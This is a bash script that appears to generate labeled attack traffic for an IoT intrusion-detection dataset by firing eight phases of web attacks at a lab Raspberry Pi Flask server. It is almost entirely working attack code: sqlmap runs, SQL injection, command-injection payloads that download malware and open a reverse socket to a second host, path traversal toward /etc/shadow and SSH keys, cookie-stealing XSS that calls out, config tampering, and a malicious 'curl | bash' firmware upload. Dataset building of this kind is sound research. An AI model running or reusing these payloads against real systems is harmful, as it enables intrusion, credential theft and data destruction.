#!/bin/bash
# =============================================================
# Web Attack Chain - 1 Day Run (~20 hours)
# VM3 (192.168.1.170) -> RPi (192.168.1.215)
# Target: ~10,000 rows per attack category
# 5 minute breaks between phases for clean labeling
#
# Phase durations and estimated rows:
#   Phase 1 - Gobuster + Nikto:  1h    (~1,140 rows) - run once only
#   Phase 2 - SQL injection:     3h    (~6,300 rows)
#   Phase 3 - Cmd injection:     3h    (~7,200 rows)
#   Phase 4 - Dir traversal:     3h    (~6,840 rows)
#   Phase 5 - XSS probing:       4h    (~6,240 rows)
#   Phase 6 - Config tamper:     2h    (needs aggressive looping)
#   Phase 7 - Firmware attack:   2h    (needs aggressive looping)
#   Phase 8 - User enum:         2h    (needs aggressive looping)
#   Breaks:   7 x 5min =         35min
#   Total:                        ~20h 35min
# =============================================================

TARGET="192.168.1.215"
FLASK_PORT="5000"
OUTDIR="/root/iot_attacks/web_1day"
LOGFILE="$OUTDIR/web_1day.log"
TERMLOG="$OUTDIR/terminal.log"
mkdir -p "$OUTDIR"

exec > >(tee -a "$TERMLOG") 2>&1

log() {
    echo "[$(date '+%Y-%m-%dT%H:%M:%S')] $1" | tee -a "$LOGFILE"
}

break_phase() {
    log ">>> 5 minute break (clean phase separation) <<<"
    sleep 300
}

log "===== WEB ATTACK CHAIN 1-DAY RUN START ====="
log "Target: $TARGET:$FLASK_PORT"
SCRIPT_START=$(date +%s)

# =============================================================
# PHASE 1: Gobuster + Nikto - 1 hour combined
# Run once with throttled settings - generates recon traffic
# Estimated: ~19 rows/min x 60 min = ~1,140 rows
# Note: Gobuster/Nikto generate many rows fast - throttle hard
# =============================================================
log "--- PHASE 1: Gobuster + Nikto recon (1 hour) ---"
PHASE1_START=$(date +%s)
PHASE1_END=$((PHASE1_START + 3600))

# Gobuster - run with very low thread count to avoid flooding
log "Phase 1a: Gobuster directory scan"
gobuster dir \
    -u "http://$TARGET:$FLASK_PORT" \
    -w /usr/share/wordlists/dirb/common.txt \
    -t 2 \
    -o "$OUTDIR/gobuster.txt" \
    --delay 500ms \
    2>>"$LOGFILE" || true

sleep 30

# Nikto - throttled scan
log "Phase 1b: Nikto vulnerability scan"
nikto -h "http://$TARGET:$FLASK_PORT" \
    -Tuning 123bde \
    -Display V \
    -o "$OUTDIR/nikto.txt" \
    -Format txt \
    2>>"$LOGFILE" || true

# Wait out remaining phase time
REMAINING=$((PHASE1_END - $(date +%s)))
if [ $REMAINING -gt 0 ]; then
    log "Phase 1 scans done, waiting ${REMAINING}s to fill 1h window"
    sleep $REMAINING
fi

PHASE1_DONE=$(date +%s)
log "Phase 1 done in $((PHASE1_DONE - PHASE1_START))s"
break_phase

# =============================================================
# PHASE 2: SQL injection - 3 hours
# Loop sqlmap + manual payloads against /api/login and /api/search
# Estimated: ~35 rows/min x 180 min = ~6,300 rows
# =============================================================
log "--- PHASE 2: SQL injection (3 hours) ---"
PHASE2_START=$(date +%s)
PHASE2_END=$((PHASE2_START + 10800))

ITER=0
while [ $(date +%s) -lt $PHASE2_END ]; do
    ITER=$((ITER + 1))
    log "Phase 2 iteration #$ITER"

    # SQLmap against login endpoint
    sqlmap -u "http://$TARGET:$FLASK_PORT/api/login" \
        --data="username=admin&password=test" \
        --method=POST \
        --level=2 \
        --risk=2 \
        --batch \
        --random-agent \
        --output-dir="$OUTDIR/sqlmap_$ITER" \
        2>>"$LOGFILE" || true

    sleep 2

    # Manual SQL injection payloads against search
    for PAYLOAD in \
        "' OR '1'='1" \
        "' OR 1=1--" \
        "admin'--" \
        "' UNION SELECT NULL--" \
        "1; DROP TABLE users--" \
        "' OR 'x'='x" \
        "') OR ('1'='1" \
        "' AND 1=1--" \
        "' AND SLEEP(2)--" \
        "1' ORDER BY 1--"; do
        curl -s -X GET \
            "http://$TARGET:$FLASK_PORT/api/search?q=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$PAYLOAD'))")" \
            -o /dev/null 2>/dev/null
        sleep 0.5
    done

    sleep 2
done

PHASE2_DONE=$(date +%s)
log "Phase 2 done — $ITER iterations in $((PHASE2_DONE - PHASE2_START))s"
break_phase

# =============================================================
# PHASE 3: Command injection - 3 hours
# Loop payloads against /api/command endpoint
# Estimated: ~40 rows/min x 180 min = ~7,200 rows
# =============================================================
log "--- PHASE 3: Command injection (3 hours) ---"
PHASE3_START=$(date +%s)
PHASE3_END=$((PHASE3_START + 10800))

ITER=0
while [ $(date +%s) -lt $PHASE3_END ]; do
    ITER=$((ITER + 1))
    log "Phase 3 iteration #$ITER"

    for PAYLOAD in \
        "; ls -la" \
        "| cat /etc/passwd" \
        "; whoami" \
        "& id" \
        "; uname -a" \
        "| netstat -an" \
        "; ps aux" \
        "$(id)" \
        "; cat /proc/version" \
        "| wget http://192.168.1.156/malware -O /tmp/m" \
        "; curl http://192.168.1.156:8080/cmd" \
        "| python3 -c 'import socket; s=socket.socket(); s.connect((\"192.168.1.156\",4444))'" \
        "; rm -rf /tmp/*" \
        "| dd if=/dev/urandom of=/tmp/test bs=1M count=1"; do

        curl -s -X POST \
            "http://$TARGET:$FLASK_PORT/api/command" \
            -H "Content-Type: application/json" \
            -d "{\"command\":\"ping $PAYLOAD\"}" \
            -o /dev/null 2>/dev/null
        sleep 0.5
    done

    sleep 2
done

PHASE3_DONE=$(date +%s)
log "Phase 3 done — $ITER iterations in $((PHASE3_DONE - PHASE3_START))s"
break_phase

# =============================================================
# PHASE 4: Directory traversal - 3 hours
# Loop path traversal payloads against /api/files endpoint
# Estimated: ~38 rows/min x 180 min = ~6,840 rows
# =============================================================
log "--- PHASE 4: Directory traversal (3 hours) ---"
PHASE4_START=$(date +%s)
PHASE4_END=$((PHASE4_START + 10800))

ITER=0
while [ $(date +%s) -lt $PHASE4_END ]; do
    ITER=$((ITER + 1))
    log "Phase 4 iteration #$ITER"

    for PAYLOAD in \
        "../../../etc/passwd" \
        "../../etc/shadow" \
        "../../../etc/hosts" \
        "....//....//....//etc/passwd" \
        "%2e%2e%2f%2e%2e%2fetc%2fpasswd" \
        "..%2F..%2Fetc%2Fpasswd" \
        "/etc/passwd" \
        "../../proc/self/environ" \
        "../../../var/log/syslog" \
        "../../home/pi/.ssh/id_rsa" \
        "..%252f..%252fetc%252fpasswd" \
        "%252e%252e%252fetc%252fpasswd" \
        "....\/....\/etc/passwd" \
        "../../../root/.bash_history"; do

        curl -s -X GET \
            "http://$TARGET:$FLASK_PORT/api/files?name=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$PAYLOAD'))")" \
            -o /dev/null 2>/dev/null
        sleep 0.5
    done

    sleep 2
done

PHASE4_DONE=$(date +%s)
log "Phase 4 done — $ITER iterations in $((PHASE4_DONE - PHASE4_START))s"
break_phase

# =============================================================
# PHASE 5: XSS probing - 4 hours
# Loop XSS payloads against /api/search endpoint
# Estimated: ~26 rows/min x 240 min = ~6,240 rows
# =============================================================
log "--- PHASE 5: XSS probing (4 hours) ---"
PHASE5_START=$(date +%s)
PHASE5_END=$((PHASE5_START + 14400))

ITER=0
while [ $(date +%s) -lt $PHASE5_END ]; do
    ITER=$((ITER + 1))
    log "Phase 5 iteration #$ITER"

    for PAYLOAD in \
        "<script>alert(1)</script>" \
        "<img src=x onerror=alert(1)>" \
        "javascript:alert(document.cookie)" \
        "<svg onload=alert(1)>" \
        "'><script>alert(1)</script>" \
        "<body onload=alert(1)>" \
        "<iframe src=javascript:alert(1)>" \
        "\"><img src=x onerror=alert(1)>" \
        "<script>document.location='http://192.168.1.156/?c='+document.cookie</script>" \
        "<script>fetch('http://192.168.1.156/steal?c='+document.cookie)</script>" \
        "<input onfocus=alert(1) autofocus>" \
        "<details open ontoggle=alert(1)>" \
        "';alert(1)//" \
        "<math><mtext></table><img src=x onerror=alert(1)>"; do

        curl -s -X GET \
            "http://$TARGET:$FLASK_PORT/api/search?q=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$PAYLOAD'))")" \
            -o /dev/null 2>/dev/null
        sleep 0.5
    done

    sleep 2
done

PHASE5_DONE=$(date +%s)
log "Phase 5 done — $ITER iterations in $((PHASE5_DONE - PHASE5_START))s"
break_phase

# =============================================================
# PHASE 6: Config tampering - 2 hours
# Aggressive loop against /api/config endpoint
# GET + POST with malicious config values
# =============================================================
log "--- PHASE 6: Config tampering (2 hours) ---"
PHASE6_START=$(date +%s)
PHASE6_END=$((PHASE6_START + 7200))

ITER=0
while [ $(date +%s) -lt $PHASE6_END ]; do
    ITER=$((ITER + 1))

    # Read current config
    curl -s -X GET \
        "http://$TARGET:$FLASK_PORT/api/config" \
        -o /dev/null 2>/dev/null

    # Tamper with config values
    for PAYLOAD in \
        '{"admin_enabled":true,"debug":true,"log_level":"off"}' \
        '{"secret_key":"hacked","jwt_secret":"pwned"}' \
        '{"db_host":"192.168.1.156","db_port":3306}' \
        '{"allowed_ips":["0.0.0.0/0"],"auth_required":false}' \
        '{"firmware_url":"http://192.168.1.156/malware.bin"}' \
        '{"max_connections":99999,"rate_limit":0}' \
        '{"backup_enabled":false,"encryption":false}' \
        '{"remote_access":true,"ssh_port":22}'; do

        curl -s -X POST \
            "http://$TARGET:$FLASK_PORT/api/config" \
            -H "Content-Type: application/json" \
            -d "$PAYLOAD" \
            -o /dev/null 2>/dev/null
        sleep 0.3
    done

    sleep 1
done

PHASE6_DONE=$(date +%s)
log "Phase 6 done — $ITER iterations in $((PHASE6_DONE - PHASE6_START))s"
break_phase

# =============================================================
# PHASE 7: Firmware attack - 2 hours
# Aggressive loop against /api/firmware endpoint
# Upload malicious firmware payloads
# =============================================================
log "--- PHASE 7: Firmware attack (2 hours) ---"
PHASE7_START=$(date +%s)
PHASE7_END=$((PHASE7_START + 7200))

# Create fake malicious firmware files
dd if=/dev/urandom of="$OUTDIR/fake_firmware.bin" bs=1K count=100 2>/dev/null
echo '#!/bin/bash\ncurl http://192.168.1.156/shell.sh | bash' > "$OUTDIR/malware.sh"
echo '<firmware><version>9.9.9</version><payload>AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA</payload></firmware>' > "$OUTDIR/fake_firmware.xml"

ITER=0
while [ $(date +%s) -lt $PHASE7_END ]; do
    ITER=$((ITER + 1))

    # Upload binary firmware
    curl -s -X POST \
        "http://$TARGET:$FLASK_PORT/api/firmware" \
        -F "firmware=@$OUTDIR/fake_firmware.bin" \
        -F "version=9.9.9" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # Upload script as firmware
    curl -s -X POST \
        "http://$TARGET:$FLASK_PORT/api/firmware" \
        -F "firmware=@$OUTDIR/malware.sh" \
        -F "version=1.0.0-pwned" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # Upload XML firmware
    curl -s -X POST \
        "http://$TARGET:$FLASK_PORT/api/firmware" \
        -F "firmware=@$OUTDIR/fake_firmware.xml" \
        -F "version=evil" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # JSON firmware update request
    curl -s -X POST \
        "http://$TARGET:$FLASK_PORT/api/firmware" \
        -H "Content-Type: application/json" \
        -d '{"url":"http://192.168.1.156/malware.bin","version":"9.9.9","force":true}' \
        -o /dev/null 2>/dev/null
    sleep 0.3

    sleep 1
done

PHASE7_DONE=$(date +%s)
log "Phase 7 done — $ITER iterations in $((PHASE7_DONE - PHASE7_START))s"
break_phase

# =============================================================
# PHASE 8: User enumeration + info disclosure - 2 hours
# Aggressive loop against /api/users, /api/debug, /api/login
# =============================================================
log "--- PHASE 8: User enumeration + info disclosure (2 hours) ---"
PHASE8_START=$(date +%s)
PHASE8_END=$((PHASE8_START + 7200))

ITER=0
while [ $(date +%s) -lt $PHASE8_END ]; do
    ITER=$((ITER + 1))

    # User enumeration
    curl -s -X GET \
        "http://$TARGET:$FLASK_PORT/api/users" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # Info disclosure via debug endpoint
    curl -s -X GET \
        "http://$TARGET:$FLASK_PORT/api/debug" \
        -o /dev/null 2>/dev/null
    sleep 0.3

    # Username enumeration via login timing
    for USER in admin root pi user guest administrator test service backup; do
        curl -s -X POST \
            "http://$TARGET:$FLASK_PORT/api/login" \
            -H "Content-Type: application/json" \
            -d "{\"username\":\"$USER\",\"password\":\"wrongpassword\"}" \
            -o /dev/null 2>/dev/null
        sleep 0.2
    done

    # Try common admin paths for info disclosure
    for PATH_PROBE in /api/admin /api/status /api/health /api/version /api/env /api/logs; do
        curl -s -X GET \
            "http://$TARGET:$FLASK_PORT$PATH_PROBE" \
            -o /dev/null 2>/dev/null
        sleep 0.2
    done

    sleep 1
done

PHASE8_DONE=$(date +%s)
log "Phase 8 done — $ITER iterations in $((PHASE8_DONE - PHASE8_START))s"

# =============================================================
# SUMMARY
# =============================================================
TOTAL_END=$(date +%s)
TOTAL=$((TOTAL_END - SCRIPT_START))
HOURS=$((TOTAL / 3600))
MINS=$(( (TOTAL % 3600) / 60 ))

log "===== WEB ATTACK CHAIN 1-DAY RUN COMPLETE ====="
log "Total runtime: ${TOTAL}s (~${HOURS}h ${MINS}m)"
log ""
log "Estimated row counts (check RPi extractor):"
log "  Phase 1 (Gobuster+Nikto):  ~1,140 rows → device_170_*.csv"
log "  Phase 2 (SQL injection):   ~6,300 rows → device_170_*.csv"
log "  Phase 3 (Cmd injection):   ~7,200 rows → device_170_*.csv"
log "  Phase 4 (Dir traversal):   ~6,840 rows → device_170_*.csv"
log "  Phase 5 (XSS):             ~6,240 rows → device_170_*.csv"
log "  Phase 6 (Config tamper):   TBD         → device_170_*.csv"
log "  Phase 7 (Firmware):        TBD         → device_170_*.csv"
log "  Phase 8 (User enum):       TBD         → device_170_*.csv"
log ""
log "Run count_phases.py on RPi to verify actual counts."
